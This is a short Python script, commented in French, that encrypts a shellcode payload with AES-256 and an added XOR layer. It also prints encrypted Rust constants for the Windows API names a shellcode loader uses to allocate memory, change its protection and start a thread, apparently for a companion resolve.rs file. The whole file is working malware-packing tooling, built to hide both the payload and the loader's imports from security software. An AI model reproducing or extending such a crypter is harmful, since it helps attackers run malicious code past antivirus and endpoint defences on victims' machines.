#!/usr/bin/env python3
import argparse
import os
import secrets
import sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

XOR_KEY = 0x5A  # Clé XOR supplémentaire

def xor_bytes(data, key):
    return bytes(b ^ key for b in data)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("payload")
    ap.add_argument("--key", required=True)
    ap.add_argument("--iv", required=True)
    args = ap.parse_args()

    with open(args.payload, "rb") as f:
        raw = f.read()
    print(f"[+] Loaded {len(raw)} bytes of shellcode")

    key = bytes.fromhex(args.key)
    iv = bytes.fromhex(args.iv)

    # Chiffrement AES-256 puis XOR
    padded_raw = pad(raw, AES.block_size)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    enc_aes = cipher.encrypt(padded_raw)
    enc = xor_bytes(enc_aes, XOR_KEY)  # Couche XOR
    
    out = os.path.splitext(args.payload)[0] + ".enc"
    with open(out, "wb") as f:
        f.write(enc)
    print(f"[+] Wrote encrypted payload -> {out} ({len(enc)} bytes)")

    # Chiffrement AES + XOR des noms d'APIs
    print("\n// --- AES-256 + XOR Encrypted API Names for resolve.rs ---")
    api_names = ["VirtualAlloc", "VirtualProtect", "CreateThread", "WaitForSingleObject", "CloseHandle", "GetLastError"]

    for name in api_names:
        data = name.encode() + b'\0'
        padded = pad(data, AES.block_size)
        cipher = AES.new(key, AES.MODE_CBC, iv)
        enc_aes = cipher.encrypt(padded)
        enc = xor_bytes(enc_aes, XOR_KEY)  # Couche XOR
        
        ident = "ENC_" + name.upper()
        body = ", ".join(f"0x{b:02X}" for b in enc)
        print(f"const {ident}: &[u8] = &[{body}];")

if __name__ == "__main__":
    main()